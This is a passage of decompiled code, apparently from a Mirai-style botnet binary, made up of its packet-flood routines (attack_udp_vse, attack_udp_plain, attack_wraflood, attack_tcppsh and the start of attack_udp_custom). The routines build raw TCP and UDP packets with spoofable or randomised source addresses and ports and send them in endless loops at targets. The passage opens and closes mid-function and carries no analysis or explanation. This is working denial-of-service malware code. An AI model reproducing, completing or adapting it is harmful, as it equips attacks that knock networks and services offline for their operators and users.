  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar8 = setsockopt(__fd,0,3,local_68,4);
    uVar12 = local_50;
    if (iVar8 != -1) {
      local_34 = uVar6 & 0xff;
      uVar1 = (ushort)local_50;
      uVar6 = local_50 & 0xffff;
      local_50 = (local_60 & 0xff) << 8 | local_60 >> 8 & 0xff;
      local_58 = local_58 & 0xff;
      local_54 = (int)(char)local_54;
      local_38 = (local_38 & 1) << 8 | 0xa0;
      for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
        rand();
        local_30 = local_68[0];
        puVar10 = (undefined1 *)calloc(0xffff,1);
        *(undefined1 **)((int)local_5c + local_30 * 4) = puVar10;
        *puVar10 = 0x45;
        puVar10[1] = (char)local_34;
        *(undefined2 *)(puVar10 + 2) = 0x3c00;
        *(ushort *)(puVar10 + 4) = uVar2 << 8 | uVar2 >> 8;
        puVar10[8] = (char)local_58;
        if (local_54 != 0) {
          *(undefined2 *)(puVar10 + 6) = 0x40;
        }
        *(int *)(puVar10 + 0xc) = iVar7;
        puVar10[9] = 6;
        *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)(local_30 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar10 + 0x14) = (ushort)((uVar12 & 0xff) << 8) | uVar1 >> 8;
        *(ushort *)(puVar10 + 0x16) = uVar3 << 8 | uVar3 >> 8;
        *(uint *)(puVar10 + 0x18) = local_50;
        *(ushort *)(puVar10 + 0x20) =
             (ushort)local_38 | (ushort)((local_3c & 1) << 9) | (ushort)((local_40 & 1) << 10) |
             (ushort)((local_44 & 1) << 0xb) | (ushort)((local_48 & 1) << 0xc) | (uVar4 & 1) << 0xd
             | *(ushort *)(puVar10 + 0x20) & 0xc00f;
        *(undefined2 *)(puVar10 + 0x28) = 0x402;
        uVar11 = rand_next();
        uVar11 = (uVar11 & 0xf) + 0x578;
        *(ushort *)(puVar10 + 0x2a) = (ushort)((uVar11 & 0xff) << 8) | (ushort)(uVar11 >> 8);
        *(undefined4 *)(puVar10 + 0x2c) = 0xa080204;
        uVar9 = rand_next();
        *(undefined4 *)(puVar10 + 0x30) = uVar9;
        *(undefined4 *)(puVar10 + 0x34) = 0;
        *(undefined4 *)(puVar10 + 0x38) = 0x6030301;
      }
      local_58 = (uint)(char)uVar4;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)local_5c + local_68[0] * 4);
          local_54 = (int)__buf + 0x14;
          iVar8 = local_68[0] * 0x18 + param_2;
          if (*(byte *)(iVar8 + 0x14) < 0x20) {
            uVar12 = *(uint *)(iVar8 + 0x10);
            local_54 = (((uVar12 >> 0x10) << 0x18 | (uVar12 >> 0x18) << 0x10) >> 0x10) +
                       ((uVar12 & 0xff) << 8 | uVar12 >> 8 & 0xff) * 0x10000;
            uVar12 = rand_next();
            uVar12 = (uVar12 >> (*(byte *)(local_68[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_54;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar12 >> 0x10) << 0x18 | (uVar12 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar12 & 0xff) << 8 | uVar12 >> 8 & 0xff) * 0x10000;
          }
          if (iVar7 == -1) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar9;
          }
          if (uVar2 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (uVar6 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (uVar3 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          if (local_60 == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar9;
          }
          if (local_4c == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar9;
          }
          if (local_58 != 0) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar5;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar5;
          __addr = (sockaddr *)(local_68[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_vse @ 00404738 ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  undefined1 uVar2;
  undefined2 uVar3;
  void *pvVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  int __fd;
  int iVar9;
  sockaddr *__addr;
  undefined1 *puVar10;
  undefined4 uVar11;
  void *__buf;
  uint local_50;
  int local_4c;
  int local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined4 local_34;
  int local_30;
  
  pvVar4 = calloc(param_1,4);
  uVar5 = attack_get_opt_int(param_3,param_4,2,0);
  uVar6 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_48 = attack_get_opt_int(param_3,param_4,5,0);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  local_34 = table_retrieve_val(2,&local_50);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_4c = 1;
    iVar9 = setsockopt(__fd,0,3,&local_4c,4);
    puVar1 = PTR_LOCAL_ADDR_004a53a0;
    if (iVar9 != -1) {
      local_44 = uVar5 & 0xff;
      local_40 = uVar6 & 0xffff;
      local_48 = (int)(char)local_48;
      local_3c = uVar7 & 0xffff;
      local_38 = uVar8 & 0xffff;
      for (local_4c = 0; local_4c < (int)param_1; local_4c = local_4c + 1) {
        local_30 = local_4c;
        puVar10 = (undefined1 *)calloc(0x80,1);
        *(ushort *)(puVar10 + 4) = (ushort)((uVar6 & 0xff) << 8) | (ushort)(uVar6 >> 8) & 0xff;
        puVar10[8] = uVar2;
        *(undefined1 **)((int)pvVar4 + local_30 * 4) = puVar10;
        *puVar10 = 0x45;
        puVar10[1] = (char)local_44;
        uVar5 = (local_50 & 0xffff) + 0x20;
        *(ushort *)(puVar10 + 2) = (ushort)((uVar5 & 0xff) << 8) | (ushort)(uVar5 >> 8) & 0xff;
        if (local_48 != 0) {
          *(undefined2 *)(puVar10 + 6) = 0x40;
        }
        uVar5 = (local_50 & 0xffff) + 0xc;
        *(ushort *)(puVar10 + 0x14) = (ushort)((uVar7 & 0xff) << 8) | (ushort)(uVar7 >> 8) & 0xff;
        puVar10[9] = 0x11;
        uVar11 = *(undefined4 *)puVar1;
        *(ushort *)(puVar10 + 0x16) = (ushort)((uVar8 & 0xff) << 8) | (ushort)(uVar8 >> 8) & 0xff;
        *(ushort *)(puVar10 + 0x18) = (ushort)((uVar5 & 0xff) << 8) | (ushort)(uVar5 >> 8) & 0xff;
        *(undefined4 *)(puVar10 + 0xc) = uVar11;
        *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)(local_30 * 0x18 + param_2 + 0x10);
        *(undefined4 *)(puVar10 + 0x1c) = 0xffffffff;
        util_memcpy(puVar10 + 0x20,local_34);
      }
      do {
        for (local_4c = 0; local_4c < (int)param_1; local_4c = local_4c + 1) {
          __buf = *(void **)((int)pvVar4 + local_4c * 4);
          iVar9 = local_4c * 0x18 + param_2;
          if (*(byte *)(iVar9 + 0x14) < 0x20) {
            uVar6 = *(uint *)(iVar9 + 0x10);
            uVar5 = rand_next();
            uVar5 = (uVar5 >> (*(byte *)(local_4c * 0x18 + param_2 + 0x14) & 0x1f)) +
                    (((uVar6 >> 0x10) << 0x18 | (uVar6 >> 0x18) << 0x10) >> 0x10) +
                    ((uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff) * 0x10000;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar5 >> 0x10) << 0x18 | (uVar5 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar5 & 0xff) << 8 | uVar5 >> 8 & 0xff) * 0x10000;
          }
          if (local_40 == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar3;
          }
          if (local_3c == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar3;
          }
          if (local_38 == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar3;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar3 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar3;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar3 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_50 + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar3;
          __addr = (sockaddr *)(local_4c * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_50 + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 00404b98 ----

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  int __fd;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  uint uVar10;
  sockaddr local_48;
  uint local_38;
  undefined4 local_34;
  uint local_30;
  sockaddr *local_2c;
  
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_38 = attack_get_opt_int(param_3,param_4,0,0x1000);
  local_34 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (uVar2 == 0xffff) {
    uVar2 = rand_next();
  }
  else {
    uVar2 = uVar2 << 8 | uVar2 >> 8;
  }
  local_30 = (uVar6 & 0xff) << 8 | (uVar6 & 0xffff) >> 8;
  iVar8 = 0;
  local_2c = &local_48;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      cVar1 = (char)local_34;
      uVar6 = local_38 & 0xffff;
      do {
        for (iVar8 = 0; iVar8 != param_1 << 2; iVar8 = iVar8 + 4) {
          pvVar9 = *(void **)((int)pvVar4 + iVar8);
          if (cVar1 != '\0') {
            rand_str(pvVar9,uVar6);
          }
          send(*(int *)((int)pvVar5 + iVar8),pvVar9,uVar6,0x4000);
        }
      } while( true );
    }
    pvVar9 = calloc(0xffff,1);
    *(void **)((int)pvVar4 + iVar8 * 4) = pvVar9;
    uVar3 = (undefined2)local_30;
    if ((uVar6 & 0xffff) == 0xffff) {
      uVar3 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar3;
    __fd = socket(2,1,0x11);
    *(int *)((int)pvVar5 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data._0_2_ = uVar2;
    local_48.sa_family = 2;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    bind(__fd,local_2c,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar10._0_2_ = param_2[1].sa_family;
      uVar10._2_1_ = param_2[1].sa_data[0];
      uVar10._3_1_ = param_2[1].sa_data[1];
      uVar7 = rand_next();
      uVar7 = (uVar7 >> ((byte)param_2[1].sa_data[2] & 0x1f)) +
              (((uVar10 >> 0x10) << 0x18 | (uVar10 >> 0x18) << 0x10) >> 0x10) +
              ((uVar10 & 0xff) << 8 | uVar10 >> 8 & 0xff) * 0x10000;
      *(uint *)(param_2->sa_data + 2) =
           (((uVar7 >> 0x10) << 0x18 | (uVar7 >> 0x18) << 0x10) >> 0x10) +
           ((uVar7 & 0xff) << 8 | uVar7 >> 8 & 0xff) * 0x10000;
    }
    connect(__fd,param_2,0x10);
    iVar8 = iVar8 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 00404e6c ----
void attack_wraflood(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  ushort uVar2;
  undefined2 uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int __fd;
  int iVar7;
  undefined4 uVar8;
  sockaddr *__addr;
  undefined1 *puVar9;
  void *__buf;
  uint auStack_d0 [11];
  undefined4 auStack_a4 [9];
  undefined1 auStack_80 [3];
  undefined1 local_7d;
  char local_79;
  char local_74;
  char local_73;
  char local_72;
  char local_71;
  int local_64;
  uint local_60;
  void *local_5c;
  uint local_58;
  int local_54;
  int local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  undefined *local_38;
  uint local_34;
  int local_30;
  undefined1 *local_2c;
  
  rand_init();
  local_5c = calloc(param_1,4);
  uVar4 = attack_get_opt_int(param_3,param_4,2,0);
  uVar1 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_58 = attack_get_opt_int(param_3,param_4,5,0);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_50 = attack_get_opt_int(param_3,param_4,0x12,0);
  local_4c = attack_get_opt_int(param_3,param_4,0xb,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xc,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_40 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_3c = attack_get_opt_int(param_3,param_4,0xf,1);
  local_38 = (undefined *)attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  local_54 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a53a0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_64 = 1;
    iVar7 = setsockopt(__fd,0,3,&local_64,4);
    if (iVar7 != -1) {
      local_34 = uVar4 & 0xff;
      local_30 = (int)(char)local_58;
      uVar5 = uVar5 & 0xff;
      local_58 = uVar6 & 0xffff;
      local_3c = (local_3c & 1) << 1 | (uint)local_38 & 1;
      local_38 = PTR_LAB_004a5340;
      for (local_64 = 0; local_64 < (int)param_1; local_64 = local_64 + 1) {
        iVar7 = local_64 * 4;
        puVar9 = (undefined1 *)calloc(0x5e6,1);
        *puVar9 = 0x45;
        *(undefined1 **)((int)local_5c + iVar7) = puVar9;
        puVar9[1] = (char)local_34;
        *(undefined2 *)(puVar9 + 2) = 0x4000;
        *(ushort *)(puVar9 + 4) = uVar1 << 8 | uVar1 >> 8;
        *(undefined2 *)(puVar9 + 6) = 0x40;
        if (uVar5 == 0) {
          uVar4 = rand_next();
          uVar5 = uVar4 % 0x1f + 100;
        }
        puVar9[8] = (char)uVar5;
        if (local_30 != 0) {
          *(undefined2 *)(puVar9 + 6) = 0x40;
        }
        puVar9[9] = 6;
        *(int *)(puVar9 + 0xc) = local_54;
        *(undefined4 *)(puVar9 + 0x10) = *(undefined4 *)(local_64 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar9 + 0x14) =
             (ushort)((local_58 & 0xff) << 8) | (ushort)(local_58 >> 8) & 0xff;
        *(ushort *)(puVar9 + 0x16) = uVar2 << 8 | uVar2 >> 8;
        *(uint *)(puVar9 + 0x18) = (local_60 & 0xff) << 8 | local_60 >> 8 & 0xff;
        puVar9[0x21] = (byte)local_3c | (byte)((local_40 & 1) << 2) | (byte)((local_44 & 1) << 3) |
                       (byte)((local_48 & 1) << 4) | (byte)((local_4c & 1) << 5) |
                       puVar9[0x21] & 0xc0;
        memcpy(auStack_d0,local_38 + 0x554c,0x2c);
        local_2c = auStack_80;
        memcpy(local_2c,PTR_LAB_004a5340 + 0x5578,0x19);
        memcpy(auStack_a4,PTR_LAB_004a5340 + 0x5594,0x24);
        uVar4 = rand_next();
        local_7d = (undefined1)auStack_a4[uVar4 % 9];
        uVar4 = rand_next();
        local_79 = (char)(uVar4 % 6) + '\x06';
        uVar4 = rand_next();
        local_74 = (char)(uVar4 % 0xfa) + '\x01';
        uVar4 = rand_next();
        local_73 = (char)(uVar4 % 0xfa) + '\x01';
        uVar4 = rand_next();
        local_72 = (char)(uVar4 % 0xfa) + '\x01';
        uVar4 = rand_next();
        local_71 = (char)(uVar4 % 0xfa) + '\x01';
        uVar4 = rand_next();
        uVar4 = auStack_d0[uVar4 % 0xb];
        *(ushort *)(puVar9 + 0x22) = (ushort)((uVar4 & 0xff) << 8) | (ushort)(uVar4 >> 8) & 0xff;
        memcpy(puVar9 + 0x28,local_2c,0x18);
        *(ushort *)(puVar9 + 0x20) = *(ushort *)(puVar9 + 0x20) & 0xff0f | 0xb0;
      }
      do {
        for (local_64 = 0; local_64 < (int)param_1; local_64 = local_64 + 1) {
          __buf = *(void **)((int)local_5c + local_64 * 4);
          iVar7 = local_64 * 0x18 + param_2;
          if (*(byte *)(iVar7 + 0x14) < 0x20) {
            uVar4 = *(uint *)(iVar7 + 0x10);
            local_4c = (((uVar4 >> 0x10) << 0x18 | (uVar4 >> 0x18) << 0x10) >> 0x10) +
                       ((uVar4 & 0xff) << 8 | uVar4 >> 8 & 0xff) * 0x10000;
            uVar4 = rand_next();
            uVar4 = (uVar4 >> (*(byte *)(local_64 * 0x18 + param_2 + 0x14) & 0x1f)) + local_4c;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar4 >> 0x10) << 0x18 | (uVar4 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar4 & 0xff) << 8 | uVar4 >> 8 & 0xff) * 0x10000;
          }
          if (local_54 == -1) {
            local_4c = rand_next();
            uVar4 = rand_next();
            local_4c = local_4c & 0xff000000 | uVar4 & 0xff0000;
            uVar4 = rand_next();
            local_4c = uVar4 & 0xff00 | local_4c;
            uVar4 = rand_next();
            *(uint *)((int)__buf + 0xc) = uVar4 & 0xff | local_4c;
          }
          if (uVar1 == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar3;
          }
          if (local_58 == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar3;
          }
          if (uVar2 == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar3;
          }
          if (local_60 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar8;
          }
          if (local_50 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar8;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar3 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar3;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar3 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2c00,0x2c);
          *(undefined2 *)((int)__buf + 0x24) = uVar3;
          __addr = (sockaddr *)(local_64 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcppsh @ 004056b4 ----
void attack_tcppsh(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  int iVar6;
  int iVar7;
  int __fd;
  int iVar8;
  undefined4 uVar9;
  sockaddr *__addr;
  undefined1 *puVar10;
  uint uVar11;
  void *__buf;
  uint uVar12;
  int local_68 [2];
  uint local_60;
  void *local_5c;
  uint local_58;
  uint local_54;
  uint local_50;
  int local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  undefined4 local_30;
  undefined1 *local_2c;
  
  local_5c = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar3 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_54 = attack_get_opt_int(param_3,param_4,5,0);
  local_50 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_4c = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  local_48 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xc,1);
  local_40 = attack_get_opt_int(param_3,param_4,0xd,1);
  local_3c = attack_get_opt_int(param_3,param_4,0xe,0);
  local_38 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_34 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar6 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  local_30 = attack_get_opt_int(param_3,param_4,1,1);
  iVar7 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a53a0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar8 = setsockopt(__fd,0,3,local_68,4);
    uVar11 = local_50;
    if (iVar8 != -1) {
      local_58 = local_58 & 0xff;
      local_68[0] = 0;
      uVar1 = (ushort)local_50;
      uVar12 = local_50 & 0xffff;
      local_54 = (uint)(char)local_54;
      local_50 = CONCAT22(local_50._2_2_,
                          (ushort)((iVar6 + 0x28U & 0xff) << 8) |
                          (ushort)(iVar6 + 0x28U >> 8) & 0xff);
      local_34 = (local_34 & 1) << 8 | 0xa0;
      while (local_68[0] < (int)param_1) {
        local_2c = (undefined1 *)local_68[0];
        puVar10 = (undefined1 *)calloc(0x5b2,1);
        puVar10[1] = uVar2;
        *(undefined1 **)((int)local_5c + (int)local_2c * 4) = puVar10;
        *puVar10 = 0x45;
        *(ushort *)(puVar10 + 2) = (ushort)local_50;
        *(ushort *)(puVar10 + 4) = uVar3 << 8 | uVar3 >> 8;
        puVar10[8] = (char)local_58;
        if (local_54 != 0) {
          *(undefined2 *)(puVar10 + 6) = 0x40;
        }
        *(int *)(puVar10 + 0xc) = iVar7;
        puVar10[9] = 6;
        *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)((int)local_2c * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar10 + 0x14) = (ushort)((uVar11 & 0xff) << 8) | uVar1 >> 8;
        *(ushort *)(puVar10 + 0x16) = uVar4 << 8 | uVar4 >> 8;
        *(uint *)(puVar10 + 0x18) = (local_60 & 0xff) << 8 | local_60 >> 8 & 0xff;
        *(ushort *)(puVar10 + 0x20) =
             (ushort)local_34 | (ushort)((local_38 & 1) << 9) | (ushort)((local_3c & 1) << 10) |
             (ushort)((local_40 & 1) << 0xb) | (ushort)((local_44 & 1) << 0xc) |
             (ushort)((local_48 & 1) << 0xd) | *(ushort *)(puVar10 + 0x20) & 0xc00f;
        local_2c = puVar10;
        iVar8 = rand();
        local_68[0] = local_68[0] + 1;
        *(short *)(local_2c + 0x22) = (short)(iVar8 % 0xffff);
      }
      local_58 = (uint)(char)local_30;
      local_54 = iVar6 + 0x14;
      local_50 = (local_54 & 0xff) << 8 | local_54 >> 8 & 0xff;
      local_48 = iVar6 + 0x28;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)local_5c + local_68[0] * 4);
          local_44 = (int)__buf + 0x14;
          iVar8 = local_68[0] * 0x18 + param_2;
          if (*(byte *)(iVar8 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar8 + 0x10);
            local_44 = (((uVar11 >> 0x10) << 0x18 | (uVar11 >> 0x18) << 0x10) >> 0x10) +
                       ((uVar11 & 0xff) << 8 | uVar11 >> 8 & 0xff) * 0x10000;
            uVar11 = rand_next();
            uVar11 = (uVar11 >> (*(byte *)(local_68[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_44;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar11 >> 0x10) << 0x18 | (uVar11 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar11 & 0xff) << 8 | uVar11 >> 8 & 0xff) * 0x10000;
          }
          if (iVar7 == -1) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar9;
          }
          if (uVar3 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (uVar12 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (uVar4 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          if (local_60 == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar9;
          }
          if (local_4c == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar9;
          }
          if (local_58 != 0) {
            rand_str((int)__buf + 0x28,iVar6);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,local_50,local_54);
          *(undefined2 *)((int)__buf + 0x24) = uVar5;
          __addr = (sockaddr *)(local_68[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_48,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_custom @ 00405d78 ----
void attack_udp_custom(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  undefined4 *puVar2;
  ushort uVar3;
  ushort uVar4;
  int *piVar5;
  uint uVar6;
  uint uVar7;
  char *__s;
  uint uVar8;
  size_t sVar9;
  void *pvVar10;
  int *piVar11;
  size_t sVar12;
  uint uVar13;
  undefined4 *puVar14;
  int iVar15;
  char *__buf;
  sockaddr local_50;
  uint local_40;
  undefined4 *local_3c;
  uint local_38;
  undefined4 local_34;
  sockaddr *local_30;
  int local_2c;
  
  local_3c = (undefined4 *)calloc(param_1,4);
  piVar5 = (int *)calloc(param_1,4);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_38 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar7 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar4 = attack_get_opt_int(param_3,param_4,0x1c,1);
  local_34 = attack_get_opt_int(param_3,param_4,1,1);
  local_50.sa_family = 0;
  local_50.sa_data[0] = '\0';
  local_50.sa_data[1] = '\0';
  local_50.sa_data[2] = '\0';
  local_50.sa_data[3] = '\0';
  local_50.sa_data[4] = '\0';
  local_50.sa_data[5] = '\0';
  local_50.sa_data[6] = '\0';
  local_50.sa_data[7] = '\0';
  local_50.sa_data[8] = '\0';
  local_50.sa_data[9] = '\0';
  local_50.sa_data[10] = '\0';
  local_50.sa_data[0xb] = '\0';
  local_50.sa_data[0xc] = '\0';
  local_50.sa_data[0xd] = '\0';
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  local_40 = attack_get_opt_int(param_3,param_4,0x1e,0);
  if (uVar3 == 0xffff) {
    uVar8 = rand_next();
    uVar8 = uVar8 % 0xfbff + 0x400;
    uVar3 = (ushort)((uVar8 & 0xff) << 8) | (ushort)(uVar8 >> 8) & 0xff;
  }
  else {
    uVar3 = uVar3 << 8 | uVar3 >> 8;
  }
  if (__s == (char *)0x0) {
    if (((uVar7 & 0xffff) == 1) && (uVar4 == 1)) {
      sVar12 = local_38 & 0xffff;
    }
    else {
      uVar13 = (uint)uVar4 - (uVar7 & 0xffff);
      uVar8 = rand_next();
      if (uVar13 == 0) {
        trap(7);
      }
      sVar12 = (uVar7 & 0xffff) + uVar8 % uVar13 & 0xffff;
    }
  }
  else {
    sVar12 = strlen(__s);
    sVar12 = sVar12 & 0xffff;
  }
  local_38 = (uVar6 & 0xff) << 8 | (uVar6 & 0xffff) >> 8;
  local_30 = &local_50;
  for (iVar15 = 0; iVar15 < (int)param_1; iVar15 = iVar15 + 1) {
    pvVar10 = calloc(0xffff,1);
    local_3c[iVar15] = pvVar10;
    uVar4 = (ushort)local_38;
    if ((uVar6 & 0xffff) == 0xffff) {
      uVar7 = rand_next();
      uVar7 = uVar7 % 0xd8ef + 10000;
